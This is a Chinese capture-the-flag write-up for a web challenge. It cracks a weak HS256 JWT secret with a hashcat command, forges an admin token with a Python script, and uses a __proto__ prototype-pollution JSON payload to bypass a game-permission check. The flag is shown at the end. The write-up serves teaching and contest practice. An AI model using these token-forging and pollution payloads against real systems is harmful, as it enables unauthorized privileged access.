---
title: 大蒜哥
categories:
  - 2026极客
  - Web
tags:
  - JWT
  - hashcat
  - 原型链污染
  - 权限绕过
description: web 困难
abbrlink: cf1dfbea
date: 2026-12-24 19:20:00
---

<!-- more -->

## 1. 前端与鉴权

- 登录界面源码里找到 `app.js`，审计前端逻辑：前端靠校验 token 鉴权，不是 cookie，token 存在 `localStorage`
- 注册普通账号，在浏览器本地存储里拿到 token；base64 解码后是 JWT，头部 `HS256` 对称加密
- payload 里 `uid` 是自增字段，当前账号 `uid` 为 2333，推测 `uid=1` 是管理员
- Burp Decoder 解码 JWT 的内容：

![Burp 解码 JWT](01-jwt-decode.png)

## 2. 爆破密钥与伪造 JWT

- JWT 分三段：
  - 第一段是 header，标明签名算法
  - 第二段是 payload，存放用户数据
  - 第三段是 signature，用密钥对前两段算出的 HMAC
- 密钥是弱口令，用 hashcat 加 `rockyou.txt` 爆破：

```bash
hashcat -m 16500 token.txt rockyou.txt
```

- 爆破出密钥 `123123`
- 用密钥重新签发 `uid=1` 的 token：

```python
import base64, json, hmac, hashlib

token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IjEiLCJ1aWQiOjIzMzMsImlhdCI6MTc5ODA5OTEyNSwiZXhwIjoxNzk4MTA2MzI1LCJpc3MiOiJnYXJsaWMtcHJpdmF0ZS1zZXJ2ZXIifQ.WyXTG4rrk5bl5hC6j3GceQno14ZOju90TTF8BOekd7k"
secret = b"123123"


def b64url_decode(s):
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)


def b64url_encode(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()


header_b64, payload_b64, _ = token.split(".")
header = json.loads(b64url_decode(header_b64))
payload = json.loads(b64url_decode(payload_b64))

payload["uid"] = 1

new_header_b64 = b64url_encode(json.dumps(header, separators=(",", ":")).encode())
new_payload_b64 = b64url_encode(json.dumps(payload, separators=(",", ":")).encode())

signing_input = f"{new_header_b64}.{new_payload_b64}".encode()
signature = hmac.new(secret, signing_input, hashlib.sha256).digest()
new_token = f"{signing_input.decode()}.{b64url_encode(signature)}"

print(new_token)
```

- 新 token：

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6IjEiLCJ1aWQiOjEsImlhdCI6MTc5ODA5OTEyNSwiZXhwIjoxNzk4MTA2MzI1LCJpc3MiOiJnYXJsaWMtcHJpdmF0ZS1zZXJ2ZXIifQ.Wgsm0H_CAOiKQJ1YDavkN7KiR3sHWMyzW0KiFAIyOKo
```

## 3. 管理员后台与原型链污染

- 把本地存储的 token 改成新 token，刷新页面进入管理员后台
- 响应体里有 `"consoleScript":"/api/admin/console-script"`，对应前端识别出管理员后动态加载的 JS 代码
- 带 token 访问这段 JS，发现一个没有用到的参数 `gta6_play`；五个游戏中只有 `gta6` 的属性值是 `false`，猜测要把它改成 `true`
- 抓包点击锁定的 `gta6`，发现是向 `launch` 发送请求，载荷为 `{"game":"gta6","settings":{"quality":"ultra"}}`
- 直接在 `settings` 里加 `gta6_play=true`，返回“GTA6 专属游玩权限只能由大蒜哥的服务器签发”，提示往对象的原型上找
- 用原型链污染把 `gta6_play=true` 注入当前对象的原型，检查权限时沿原型链就能取到：

```json
{
  "game": "gta6",
  "settings": {
    "quality": "ultra",
    "__proto__": {
      "gta6_play": true
    }
  }
}
```

- **原理**
  - 后端合并 `settings` 时把 `__proto__` 当普通键递归处理，污染 `Object.prototype`
  - 检查 `gta6_play` 时对象自身没有该属性，沿原型链取到 `true`，绕过权限校验

拿到 flag

`SYC{I_ReAlLy_WaNt_To_PlaY_GTA_6}`
